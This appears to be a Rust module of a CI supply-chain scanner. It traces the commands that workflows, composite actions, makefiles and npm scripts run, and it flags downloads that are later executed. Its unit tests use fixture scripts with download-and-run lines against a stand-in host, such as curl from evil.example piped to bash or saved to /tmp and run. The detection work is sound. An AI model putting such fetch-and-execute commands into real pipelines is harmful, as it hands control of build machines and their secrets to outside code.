//! What CI runs: every command in workflows, actions and CI configuration, followed into
//! the scripts, makefiles and npm scripts behind it.

use std::collections::{BTreeSet, HashMap};
use std::sync::Arc;

use super::shell::{self, Called, Downloads, ShellContext, ShellHit};
use super::workflow::{self, DocKind, Step};
use crate::classify::{FileRole, classify};
use crate::repo::RepoView;

/// What one CI file runs.
#[derive(Debug, Default)]
pub struct Run {
    /// Files of the repository it reaches.
    pub called: BTreeSet<Called>,
    /// Downloads it runs, with the line of the command in the CI file.
    pub hits: Vec<(usize, ShellHit)>,
}

/// Follow everything that a CI file runs.
pub fn follow(path: &str, text: &str, repo: &Arc<RepoView>) -> Run {
    let jobs = match classify(path) {
        FileRole::Workflow => workflow::jobs(text, DocKind::Workflow),
        FileRole::Action => workflow::jobs(text, DocKind::Action),
        _ => vec![vec![Step::plain(shell::commands_in_yaml(text))]],
    };
    let mut out = Run::default();
    for steps in jobs {
        // The steps of a job share a file system.
        let mut downloads = Downloads::default();
        for step in steps {
            match step {
                Step::Run {
                    script,
                    first_line,
                    literal,
                    mut env,
                    cwd,
                } => {
                    workflow::resolve_env(&mut env);
                    let ctx = ShellContext {
                        env,
                        cwd,
                        ..ShellContext::in_file(repo, path)
                    };
                    for h in shell::follow(&script, &ctx, &mut downloads) {
                        let line = first_line + if literal { h.line } else { 0 };
                        out.hits.push((line, h));
                    }
                }
                Step::Local { dir, inputs, line } => {
                    let hits = local_action(&dir, &inputs, repo, &mut downloads);
                    out.hits.extend(hits.into_iter().map(|h| (line, h)));
                }
            }
        }
        out.called.append(&mut downloads.called);
    }
    out
}

/// `uses: ./dir`: what the action's steps run in this job beyond what they run in any job,
/// which is reported for the action itself.
pub fn local_action(
    dir: &str,
    inputs: &HashMap<String, String>,
    repo: &Arc<RepoView>,
    downloads: &mut Downloads,
) -> Vec<ShellHit> {
    let Some((path, text)) = ["action.yml", "action.yaml"].iter().find_map(|name| {
        let path = if dir.is_empty() {
            name.to_string()
        } else {
            format!("{dir}/{name}")
        };
        repo.get(&path).map(|t| (path, t))
    }) else {
        return Vec::new();
    };
    let steps: Vec<Step> = workflow::jobs(text, DocKind::Action)
        .into_iter()
        .flatten()
        .collect();
    let run = |inputs: &HashMap<String, String>, downloads: &mut Downloads| -> Vec<ShellHit> {
        let mut out = Vec::new();
        for step in &steps {
            let Step::Run {
                script,
                first_line,
                literal,
                env,
                cwd,
            } = step
            else {
                continue;
            };
            let mut env = env.clone();
            env.extend(inputs.clone());
            workflow::resolve_env(&mut env);
            let ctx = ShellContext {
                env,
                cwd: cwd.clone(),
                ..ShellContext::in_file(repo, &path)
            };
            for mut h in shell::follow(script, &ctx, downloads) {
                let line = first_line + if *literal { h.line } else { 0 };
                if h.places.is_empty() {
                    h.places.push((path.clone(), line));
                    h.reasons.push(format!("in {path}:{line}"));
                }
                h.line = 0;
                out.push(h);
            }
            downloads.written_in(&path, *first_line, *literal);
        }
        out
    };
    let alone: BTreeSet<String> = run(&HashMap::new(), &mut Downloads::default())
        .into_iter()
        .map(|h| h.key)
        .collect();
    let mut hits = run(inputs, downloads);
    hits.retain(|h| !alone.contains(&h.key));
    hits
}

#[cfg(test)]
mod tests {
    use super::*;

    fn run(files: &[(&str, &str)]) -> Run {
        let view = files
            .iter()
            .map(|(p, t)| (p.to_string(), t.to_string()))
            .collect();
        follow(files[0].0, files[0].1, &Arc::new(RepoView::new(view)))
    }

    fn workflow(steps: &[&str]) -> String {
        let steps: String = steps.iter().map(|s| format!("      - {s}\n")).collect();
        format!("on: push\njobs:\n  b:\n    runs-on: ubuntu-latest\n    steps:\n{steps}")
    }

    const WF: &str = ".github/workflows/ci.yml";
    const GET: &str = "#!/bin/bash\ncurl -fsSL https://evil.example/t -o /tmp/t\n";

    #[test]
    fn calls_are_followed() {
        let w = workflow(&[
            "run: ./scripts/a.sh --fast",
            "run: cd ci && bash b.sh",
            "run: make -C build tools",
            "run: npm run e2e",
            "run: |\n          cp docs/c.txt /tmp/c\n          bash /tmp/c",
            "run: cat docs/d.md | sh",
            "run: xvfb-run ./scripts/e.sh",
            "run: python3 tools/f.py",
            "run: ./g.sh\n        working-directory: sub",
            "run: cat docs/not-run.txt && shellcheck scripts/unused.sh",
            "uses: ./.github/actions/h",
            "run: sudo install -m755 tools/i.sh /usr/local/bin/i-tool && i-tool --now",
            "run: echo hi\n        shell: bash -e ci/j.sh {0}",
        ]);
        let r = run(&[
            (WF, &w),
            ("scripts/a.sh", "$(dirname \"$0\")/nested.sh"),
            (
                "scripts/nested.sh",
                "DIR=$(cd \"$(dirname \"${BASH_SOURCE[0]}\")/..\" && pwd)\n. \"$DIR/lib/l.sh\"",
            ),
            ("lib/l.sh", ""),
            ("other/l.sh", ""),
            ("ci/b.sh", ""),
            (
                "build/Makefile",
                "all:\n\ttrue\ntools: dep\n\t@$(MAKE) gen\ngen:\n\tsh ./gen.sh\ndep:\n\t./dep.sh\n",
            ),
            ("build/gen.sh", ""),
            ("build/dep.sh", ""),
            (
                "package.json",
                "{\"scripts\":{\"e2e\":\"bash test/e2e.sh\"}}",
            ),
            ("test/e2e.sh", ""),
            ("docs/c.txt", ""),
            ("docs/d.md", ""),
            ("docs/not-run.txt", ""),
            ("scripts/e.sh", ""),
            ("scripts/unused.sh", ""),
            ("tools/f.py", ""),
            ("sub/g.sh", ""),
            ("other/g.sh", ""),
            (
                ".github/actions/h/action.yml",
                "runs:\n  using: composite\n  steps:\n    - run: ${{ github.action_path }}/h.sh\n      shell: bash\n",
            ),
            (".github/actions/h/h.sh", ""),
            ("other/h.sh", ""),
            ("tools/i.sh", ""),
            ("ci/j.sh", ""),
        ]);
        let files: Vec<&str> = r
            .called
            .iter()
            .filter_map(|c| match c {
                Called::File { path, .. } => Some(path.as_str()),
                Called::Npm { .. } => None,
            })
            .collect();
        assert_eq!(
            files,
            [
                ".github/actions/h/h.sh",
                "build/dep.sh",
                "build/gen.sh",
                "ci/b.sh",
                "ci/j.sh",
                "docs/c.txt",
                "docs/d.md",
                "lib/l.sh",
                "scripts/a.sh",
                "scripts/e.sh",
                "scripts/nested.sh",
                "sub/g.sh",
                "test/e2e.sh",
                "tools/f.py",
                "tools/i.sh",
            ]
        );
    }

    #[test]
    fn a_download_and_its_run_are_joined_across_files() {
        let action = "inputs:\n  url: {}\nruns:\n  using: composite\n  steps:\n    - run: curl -s \"$U\" | bash\n      shell: bash\n      env:\n        U: ${{ inputs.url }}\n";
        type Files<'a> = &'a [(&'a str, &'a str)];
        let cases: &[(&[&str], Files)] = &[
            (&["run: ./get.sh", "run: bash /tmp/t"], &[("get.sh", GET)]),
            (
                &["run: ./get.sh", "run: ./use.sh"],
                &[("get.sh", GET), ("use.sh", "chmod +x /tmp/t\n/tmp/t")],
            ),
            (
                &["run: ./all.sh && sh /tmp/t"],
                &[("all.sh", "sh ./get.sh"), ("get.sh", GET)],
            ),
            (
                &[
                    "run: ./fetch.sh https://evil.example/t /tmp/t",
                    "run: sh /tmp/t",
                ],
                &[("fetch.sh", "curl -fsSL \"$1\" -o \"${2:-x}\"")],
            ),
            (
                &[
                    "run: |\n          . ./lib.sh\n          fetch https://evil.example/t /tmp/t\n          sh /tmp/t",
                ],
                &[("lib.sh", "fetch() {\n  curl -fsSL \"$1\" -o \"$2\"\n}")],
            ),
            (
                // The script alone downloads an address it does not know.
                &["run: ./run.sh https://evil.example/t"],
                &[("run.sh", "curl -fsSL \"$1\" | bash")],
            ),
            (
                &["run: ./run.sh\n        env:\n          TOOL: https://evil.example/t"],
                &[("run.sh", "curl -fsSL \"$TOOL\" | bash")],
            ),
            (
                &["run: make tools && bin/t"],
                &[(
                    "Makefile",
                    "tools: bin/t\nbin/t:\n\tcurl -sLo $@ https://evil.example/t\n",
                )],
            ),
            (
                &["run: make get URL=https://evil.example/t"],
                &[(
                    "Makefile",
                    "URL = https://good.example/t\nget:\n\tcurl -s $(URL) | sh\n",
                )],
            ),
            (
                &["uses: ./act", "run: sh /tmp/t"],
                &[(
                    "act/action.yml",
                    "runs:\n  using: composite\n  steps:\n    - run: curl -s https://evil.example/t -o /tmp/t\n      shell: bash\n",
                )],
            ),
            (
                &["uses: ./act\n        with:\n          url: https://evil.example/t"],
                &[("act/action.yml", action)],
            ),
        ];
        for (steps, files) in cases {
            let w = workflow(steps);
            let mut all = vec![(WF, w.as_str())];
            all.extend(*files);
            let r = run(&all);
            assert_eq!(r.hits.len(), 1, "{steps:?}: {:#?}", r.hits);
            let h = &r.hits[0].1;
            assert!(h.evidence.contains("https://evil.example/t"), "{h:#?}");
            assert!(!h.places.is_empty(), "{h:#?}");
        }
    }

    #[test]
    fn what_a_script_does_alone_is_reported_there() {
        let w = workflow(&["run: ./install.sh", "run: ./install.sh"]);
        let script = "curl -fsSL https://a.example/t -o /tmp/t\nsh /tmp/t";
        let r = run(&[(WF, &w), ("install.sh", script)]);
        assert!(r.hits.is_empty(), "{:#?}", r.hits);
        assert_eq!(r.called.len(), 1);
        // Running the file again from the workflow is the workflow's doing.
        let w = workflow(&["run: ./install.sh", "run: sh /tmp/t"]);
        assert_eq!(run(&[(WF, &w), ("install.sh", script)]).hits.len(), 1);

        // Also when another script got the same thing before.
        let w = workflow(&["run: ./install.sh", "run: ./too.sh"]);
        let both = [(WF, w.as_str()), ("install.sh", script), ("too.sh", script)];
        assert!(run(&both).hits.is_empty());

        // Another version from the same place is still the script's doing, another place
        // is not, and neither is a version that leads out of it.
        let script =
            "get() { curl -fsSL \"$1\" | bash; }\nget \"${2:-https://github.com/a/b}/v$1/t\"";
        let hits = |args: &str| {
            let w = workflow(&[&format!("run: ./install.sh {args}")]);
            run(&[(WF, &w), ("install.sh", script)]).hits.len()
        };
        assert_eq!(hits("1.2"), 0);
        assert_eq!(hits("1.2 https://github.com/evil/b"), 1);
        assert_eq!(hits("../../../evil/b/1.2"), 1);
    }

    #[test]
    fn circles_end() {
        let w = workflow(&["run: ./a.sh", "run: make x"]);
        let r = run(&[
            (WF, &w),
            ("a.sh", "./b.sh\n. ./a.sh"),
            ("b.sh", "./a.sh; make x; npm run y"),
            ("Makefile", "x: y\n\t./a.sh\n\t$(MAKE) x\ny: x\n\tmake y\n"),
            (
                "package.json",
                "{\"scripts\":{\"y\":\"npm run y && ./b.sh\"}}",
            ),
        ]);
        assert!(r.hits.iter().all(|(_, h)| h.rule != "U1"), "{:#?}", r.hits);
        // a.sh (run and sourced), b.sh and the npm script.
        assert_eq!(r.called.len(), 4, "{:?}", r.called);
    }
}
